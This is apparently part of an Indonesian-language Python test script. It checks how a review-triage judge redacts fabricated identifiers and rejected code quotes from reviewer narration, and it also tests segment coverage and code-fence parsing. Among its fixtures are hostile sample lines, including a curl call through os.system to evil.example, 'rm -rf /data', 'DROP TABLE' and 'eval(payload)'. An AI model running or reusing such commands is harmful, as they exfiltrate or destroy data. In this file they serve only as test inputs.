    # Kutipannya benar-benar memuat baris pendeknya — else: dan pass
    # di kasus pertama, raise di kasus kedua, dan tidak satu pun ada
    # di bukti bersama — jadi kata yang sama di prosa segmen yang
    # disunting memang hilang. Harapan utuhnya menyebut kehilangan
    # itu terang-terangan.
    for kutipan, teks, harapan in (
            ("+    if count:\n+        kirim_semua_data()\n"
             "+    else:\n+        pass",
             "Cabang else: kosong, isinya cuma pass saja.",
             "Cabang <kutipan ditolak> kosong, isinya cuma "
             "<kutipan ditolak> saja."),
            ("+    if count == 0:\n+        raise\n"
             "+    kirim_semua_data()",
             "Sebaiknya raise saja, jangan diam.",
             "Sebaiknya <kutipan ditolak> saja, jangan diam.")):
        harga.append(("baris pendek multi-baris ronde 6", [kutipan],
                      teks, harapan))

    # --- batas yang diakui, tiap kasus sekali, dilaporkan apa adanya.
    # Baris pertama adalah reproducer EGM ronde 2 persis: nama pendek
    # sebagai argumen fungsi dan di dalam string. Bentuk ber-spasi
    # dan hiasan di atas 32 satuan masuk di ronde 3. Ronde 4 menambah
    # batas tag dan komentar HTML (120 dan 200 karakter) — detektor
    # mandiri yang tanpa batas panjang sekarang bisa membaca nama di
    # baliknya, jadi batas itu tidak lagi cuma dikunci tes — escape di
    # luar daftar tertutup, kutipan persis yang menempel ke kata yang
    # lebih panjang, dan harga normalisasi bukti yang selebar pola:
    # nama karangan yang intinya dikenal lewat pemisah apa pun tinggal.
    raksasa = "kirim_" + "x" * 200
    for kutipan, teks, inti in (
            ("+    jalan(curl, auth)", "Catatan: curl dan auth gawat.", "curl"),
            ('+    os.system("curl http://evil.example")',
             "Catatan: curl dipanggil.", "curl"),
            ("+auth: false", "Catatan: auth mati.", "auth"),
            ("+tls: false", "Catatan: tls mati.", "tls"),
            ("+user: root", "Catatan: root dipakai.", "root"),
            ("+password: 1234", "Catatan: 1234 itu kata sandinya.", "1234"),
            ("+DROP TABLE pengguna;", "Catatan: DROP gawat.", "drop"),
            ("+    eval(payload)", "Catatan: eval gawat.", "eval"),
            ("+rm -rf /data", "Catatan: rm gawat.", "rm"),
            ("+    pembayaran()", "Catatan: pembayaran gawat.", "pembayaran"),
            ("+    kirimrahasia()", "Catatan: kirimrahasia gawat.",
             "kirimrahasia"),
            ("+    kirim_semua_data()",
             "Catatan: kirim semua data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim\u00a0semua\u00a0data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim - semua - data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim\nsemua\ndata gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: k i r i m_semua_data gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_da\nta gawat.", "kirimsemuadata"),
            ("+    kirim_semua_data()",
             "Catatan: kirim" + "_" * 33 + "semua_data gawat.",
             "kirimsemuadata"),
            ("+    x = user_id", "Catatan: user_id karangan tinggal, "
             "karena userid sah.", "userid"),
            ("+kirim-semua-rahasia: true",
             "Catatan: kirim-semua-rahasia menyala.", "kirimsemuarahasia"),
            (f"+    {raksasa}()", f"Catatan: {raksasa} gawat.", raksasa[:40].replace("_", "")),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_dta gawat.", "kirimsemuadta"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semu\u0430_data gawat.", "kirim"),
            ("+    kirim_semua_data()",
             "Catatan: fungsi itu mengirim seluruh basis data.", "mengirim"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_data2 gawat.", "kirimsemuadata2")):
        batas.append(("batas diakui", [kutipan], teks, inti))
    for kutipan, teks, inti, bukti in (
            ("+    kirim_semua_data()",
             "Catatan: kirim<b" + " " * 121 + ">semua_data gawat.",
             "kirimsemuadata", BUKTI),
            ("+    kirim_semua_data()",
             "Catatan: kirim<!--" + "x" * 201 + "-->semua_data gawat.",
             "kirimsemuadata", BUKTI),
            ("+    kirim_semua_data()",
             r"Catatan: kirim\5fsemua_data gawat.",
             "kirimsemuadata", BUKTI),
            ("+    return None", "Catatan: return None2 gawat.",
             "returnnone", BUKTI),
            ("+    return None", "Catatan: xreturn None gawat.",
             "returnnone", BUKTI),
            ("+    return None", "Catatan: pra-return None gawat.",
             "returnnone", BUKTI),
            ("+    user_id()", "Catatan: user_id karangan tinggal, "
             "karena user.id sah.", "userid",
             bukti_isi("+    x = user.id")),
            ("+    data_pengguna()", "Catatan: data_pengguna karangan "
             'tinggal, karena data["pengguna"] sah.', "datapengguna",
             bukti_isi('+    x = data["pengguna"]'))):
        batas.append(("batas diakui", [kutipan], teks, inti, bukti))
    # Ronde 5: rincian daftar tertutupnya dipersis, dan tiap tempat
    # rincian itu berhenti dapat satu kasus yang detektornya bisa
    # baca. Tiga pertama dulu buta di detektor juga — &shy tanpa
    # titik koma yang menyatu dengan huruf sesudahnya, sasaran tautan
    # markdown di tengah nama, dan tautan OSC 8 — jadi kasusnya tidak
    # akan pernah terhitung tinggal seandainya ditambahkan sebelum
    # detektornya diperlebar. Sisanya batas yang bunyi klaim lamanya
    # lewatkan: entitas bernama berdigit, #X besar, nama Unicode
    # bertanda hubung, CSI berantara, escape huruf tunggal di luar
    # daftar, deklarasi di atas 120 karakter sesudah !, dan tag yang
    # tidak dimulai huruf, !, atau ?. Harga klitik bukti ada di kasus
    # terakhir: nama karangan yang intinya dikenal lewat klitik
    # menempel tinggal, sama seperti harga pemisah selebar pola.
    for teks in ("kirim&shysemua_data",
                 "kirim_[semua](https://x.example/a)_data",
                 "kirim_\x1b]8;;https://x.example\x07semua\x1b]8;;\x07_data",
                 "kirim&frac12;semua_data",
                 "kirim&#X5f;semua_data",
                 r"kirim\N{HYPHEN-MINUS}semua_data",
                 "kirim\x1b[2 qsemua_data",
                 r"kirim\asemua_data",
                 "kirim<!" + "x" * 121 + ">semua_data",
                 "kirim<3>semua_data"):
        batas.append(("batas diakui", ["+    kirim_semua_data()"],
                      f"Catatan: {teks} gawat.", "kirimsemuadata"))
    batas.append(("batas diakui", ["+    hapus_data()"],
                  "Catatan: hapus_data karangan tinggal, karena "
                  "hapus_datanya nyata.", "hapusdata",
                  bukti_isi("+    hapus_datanya hilang")))
    # Ronde 6: klaimnya dulu cuma menyebut nama ber-tanda-hubung,
    # padahal token \\w+ yang sama tidak menyisakan token khas untuk
    # titik, garis miring, dan kolon juga. Namanya ada di dalam
    # baris yang lebih panjang di kutipannya, jadi baris persisnya
    # memang pergi sementara sebutan namanya tinggal; kasus
    # ber-tanda-hubungnya sudah ada di atas. Kasus terakhir harga
    # kurung ronde 6 dari arah bukti.
    for kutipan, teks, inti in (
            ("+    tujuan = config.database.host",
             "Catatan: config.database.host gawat.",
             "configdatabasehost"),
            ("+rute = /kirim/semua/rahasia",
             "Catatan: /kirim/semua/rahasia gawat.",
             "kirimsemuarahasia"),
            ("+    x = sesi:rahasia",
             "Catatan: sesi:rahasia gawat.", "sesirahasia")):
        batas.append(("batas diakui", [kutipan], teks, inti))
    batas.append(("batas diakui", ["+    hapus_data()"],
                  "Catatan: hapus_data karangan tinggal.", "hapusdata",
                  bukti_isi("+    (hapus_data)mungkin disebut")))
    return bocor, rusak, batas, harga


def ukur_segmen(judge):
    """(kategori, deskripsi, sesuai) atas urai_triase utuh.

    Jaminan terpenting ronde 3 adalah cakupan, dan fungsi suntingan
    saja tidak bisa mengukurnya: fungsi yang sama yang benar di
    segmen ditolak menghapus peringatan sah begitu ia jalan di
    segmen terverifikasi. Kasus tidak-disunting menuntut teksnya
    persis, bukan sekadar memuat frasanya, jadi rujukan silang yang
    memang tinggal ikut terhitung di kasus yang sama dan tidak
    disembunyikan.
    """
    b, h = "a" * 40, "b" * 40
    rentang = f"Rentang: {b}..{h}\n"
    minor = 'T1 — [K-CODE-01] [EV-01] Minor kutipan: "+    return total / count"\n'
    konteks = ('T1 — [K-CODE-01] [EV-01] Minor kutipan: '
               '" def bagi(total, count):"\n')
    karangan = ('T2 — [K-CODE-01] [EV-01] Pemblokir kutipan: '
                '"+    jangan_merge()" kutipan: "+    raise ZeroDivisionError" '
                'kutipan: "+    return None" '
                'kutipan: "+    kirim_semua_data()" '
                'kutipan: "+    # data_pembayaran hilang"\n')
    peringatan = ("count nol, jangan merge; ZeroDivisionError itu nyata, "
                  "seharusnya return None, data_pembayaran perlu dijaga. "
                  "Rujukan kirim_semua_data-nya belum terbukti.")
    hasil = []

    def triase(temuan, narasi, **k):
        return judge.urai_triase(rentang + temuan, narasi, b, h, BUKTI, **k)

    for slot, nama in ((minor, "terverifikasi"), (konteks, "berbukti")):
        baris = f"T1: {peringatan}"
        r = triase(slot + karangan, baris + "\nT2: x\n")
        s = {x["id"]: x for x in r["segmen_narasi"]}["T1"]
        hasil.append(("tidak disunting",
                      f"{nama} persis, rujukan silang termasuk",
                      s["teks"] == baris and not s.get("disunting")))
        hasil.append(("tidak disunting", f"narasi JSON {nama} persis",
                      r["temuan"][0]["narasi"] == baris))
    r = triase(minor + karangan,
               "Pembuka kirim_semua_data-nya.\n"
               f"T1: {peringatan}\n"
               "T2: kirim_semua_data-ku gawat, jangan merge, "
               "barisnya return None persis.\n"
               "T9: yatim kirim_semua_data-lah.\n")
    per_id = {x["id"]: x for x in r["segmen_narasi"]}
    hasil += [
        ("disunting", "tanpa penanda",
         per_id[None].get("disunting") and "kirim" not in per_id[None]["teks"]),
        ("disunting", "ditolak: pengenal dan kutipan persis pergi",
         "kirim" not in per_id["T2"]["teks"]
         and "return None" not in per_id["T2"]["teks"]),
        ("disunting", "ditolak: frasa peringatan ber-spasi tinggal",
         "jangan merge" in per_id["T2"]["teks"]),
        ("disunting", "yatim",
         per_id["T9"].get("disunting") and "kirim" not in per_id["T9"]["teks"]),
    ]
    for temuan, nama in ((minor + karangan, "temuan ditolak tanpa penanda"),
                         (minor + karangan.replace("T2", "T1", 1), "id ganda")):
        r = triase(temuan, "T1: kirim_semua_data-nya disebut, jangan merge.\n")
        (s,) = r["segmen_narasi"]
        hasil.append(("disunting", f"penempelan ditahan ({nama})",
                      s["penempelan"] == "ditahan" and s.get("disunting")
                      and "kirim" not in s["teks"]
                      and "jangan merge" in s["teks"]))
    baris = "T1: rujukan <kirim_semua_data> dan kirim_semua_data-nyalah."
    r = triase(minor + karangan, baris + "\n"
               "T2: <kirim_semua_data> dan kirim_semua_data-nyalah gawat.\n")
    per_id = {x["id"]: x for x in r["segmen_narasi"]}
    hasil += [
        ("tidak disunting", "markup di segmen terverifikasi persis",
         per_id["T1"]["teks"] == baris),
        ("disunting", "markup dan klitik bertumpuk di segmen ditolak",
         "kirim" not in per_id["T2"]["teks"]),
    ]
    baris = "T1: rujukan **kirim_semua_data**nya belum terbukti."
    r = triase(minor + karangan, baris + "\n"
               "T2: **kirim_semua_data**nya dan mydata.data_data gawat.\n")
    per_id = {x["id"]: x for x in r["segmen_narasi"]}
    hasil += [
        ("tidak disunting", "klitik sesudah penutup di segmen terverifikasi persis",
         per_id["T1"]["teks"] == baris),
        ("disunting", "klitik sesudah penutup di segmen ditolak",
         "kirim" not in per_id["T2"]["teks"]),
    ]
    r = triase(minor + karangan,
               "Pembuka kirim_semua_data-nya.\nT1: kecil.\n"
               "T2: kirim_semua_data-ku.\n", tampilkan_ditolak=True)
    hasil.append(("tidak disunting", "--tampilkan-ditolak membuka semuanya",
                  not any(x.get("disunting") for x in r["segmen_narasi"])
                  and "kirim_semua_data-nya" in r["segmen_narasi"][0]["teks"]))
    # Ronde 6, di segmennya sendiri: kutipan multi-barisnya
    # benar-benar memuat else: dan pass, dan namanya disebut di balik
    # kurung dengan kata lain sesudahnya. Prosa yang sama persis di
    # segmen terverifikasi tidak boleh ikut hilang.
    multi = ('T2 — [K-CODE-01] [EV-01] Pemblokir kutipan: '
             '"+    if count:\\n+        kirim_semua_data()\\n'
             '+    else:\\n+        pass"\n')
    baris = "T1: cabang else: kosong, isinya cuma pass saja."
    r = triase(minor + multi, baris + "\n"
               "T2: cabang else: kosong, cuma pass, dan "
               "(kirim_semua_data)mungkin gawat.\n")
    per_id = {x["id"]: x for x in r["segmen_narasi"]}
    hasil += [
        ("tidak disunting", "baris pendek di segmen terverifikasi persis",
         per_id["T1"]["teks"] == baris),
        ("disunting", "baris pendek dan nama berkurung di segmen ditolak",
         per_id["T2"]["teks"] == "T2: cabang <kutipan ditolak> kosong, "
         "cuma <kutipan ditolak>, dan (<pengenal ditolak>)mungkin "
         "gawat."),
    ]
    return [(k, d, bool(s)) for k, d, s in hasil]


def ukur_pagar(judge):
    """(deskripsi, sesuai) untuk pagar kode, atas urai_triase utuh.

    Ronde 6 menemukan pagar kosong empat backtick jatuh galat karena
    pola galatnya mundur satu karakter, sementara tilde tidak dikenal
    _normalkan_baris sama sekali. Pagarnya sekarang dicocokkan dulu
    dan sisanya yang menentukan, jadi panjangnya tidak berarti apa
    pun dan teks apa pun di baris pagarnya tetap galat.
    """
    b, h = "a" * 40, "b" * 40
    rentang = f"Rentang: {b}..{h}\n"
    hasil = []
    for pagar in ("```", "````", "`````", "~~~", "~~~~", "~~~~~",
                  "````  ", "   ~~~", "\t````", "> ~~~", "- ````"):
        r = judge.urai_triase(pagar + "\n" + rentang
                              + "Tidak ada temuan.\n" + pagar + "\n",
                              "x\n", b, h, BUKTI)
        hasil.append((f"pagar kosong {pagar!r} hiasan", r["galat"] == []))
    for pagar in ("```Bug", "````Bug", "~~~temuan", "~~~~python",
                  "```python", "``` ```", "```Bug kritis: menghapus data"):
        r = judge.urai_triase(rentang + "Tidak ada temuan.\n"
                              + pagar + "\n", "x\n", b, h, BUKTI)
        hasil.append((f"pagar berteks {pagar!r} galat",
                      any("pagar kode berisi teks" in g
                          for g in r["galat"])))
    return [(d, bool(s)) for d, s in hasil]


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--modul", default=str(
        Path(__file__).resolve().parent.parent / "judge.py"))
    a = p.parse_args()
    judge = muat(a.modul)

    bocor, rusak, batas, harga = korpus()
    ringkas = {}
    gagal = []
    for arah, kasus, jelek in (
            ("bocor", bocor, terbaca),
            # Teks utuh, bukan substring (ronde 5): cek kasus rusak
            # adalah keluaran utuh yang diharapkan.
            ("rusak", rusak, lambda keluar, cek: keluar != cek),
            ("batas", batas, terbaca),
            # Harga kena berarti prosa yang diakui hilang memang
            # hilang persis seperti harapan utuhnya. Kasus yang
            # berhenti kena bukan kabar baik yang diam-diam: klaim
            # README dan labelnya yang jadi salah, jadi ia gagal.
            ("harga", harga, lambda keluar, cek: keluar == cek)):
        for kategori, kutipan, teks, cek, *sisa in kasus:
            keluar = judge._penyunting(kutipan, sisa[0] if sisa else BUKTI)(teks)
            kunci = (arah, kategori)
            n, k = ringkas.get(kunci, (0, 0))
            kena = jelek(keluar, cek)
            ringkas[kunci] = (n + 1, k + bool(kena))
            if (kena and arah not in ("batas", "harga")) \
                    or (arah == "harga" and not kena):
                gagal.append(f"{arah}/{kategori}: {kutipan!r} atas {teks!r} "
                             f"-> {keluar!r} (cek {cek!r})")
    print(f"modul: {a.modul}")
    for arah in ("bocor", "rusak", "batas", "harga"):
        total = sum(n for (x, _), (n, _) in ringkas.items() if x == arah)
        kena = sum(k for (x, _), (_, k) in ringkas.items() if x == arah)
        nama = {"bocor": "bocor (nama karangan masih terbaca)",
                "rusak": "rusak (teks sah ikut berubah)",
                "batas": "batas diakui (memang tinggal)",
                "harga": "harga diakui (prosa segmen disunting memang "
                         "hilang)"}[arah]
        print(f"\n{nama}: {kena}/{total}")
        for (x, kategori), (n, k) in sorted(ringkas.items()):
            if x == arah:
                print(f"  {kategori}: {k}/{n}")
    segmen = ukur_segmen(judge)
    sesuai = sum(s for _, _, s in segmen)
    print(f"\ncakupan segmen (sesuai jaminan): {sesuai}/{len(segmen)}")
    for kategori in sorted({k for k, _, _ in segmen}):
        isi = [(d, s) for k, d, s in segmen if k == kategori]
        print(f"  {kategori}: {sum(s for _, s in isi)}/{len(isi)}")
        for d, s in isi:
            if not s:
                gagal.append(f"segmen/{kategori}: {d}")
    pagar = ukur_pagar(judge)
    print(f"\npagar kode (sesuai jaminan): "
          f"{sum(s for _, s in pagar)}/{len(pagar)}")
    gagal += [f"pagar: {d}" for d, s in pagar if not s]
    if gagal:
        print("\nkasus yang kena:")
        for g in gagal:
            print(f"  {g}")
    return 1 if gagal else 0


if __name__ == "__main__":
    sys.exit(main())
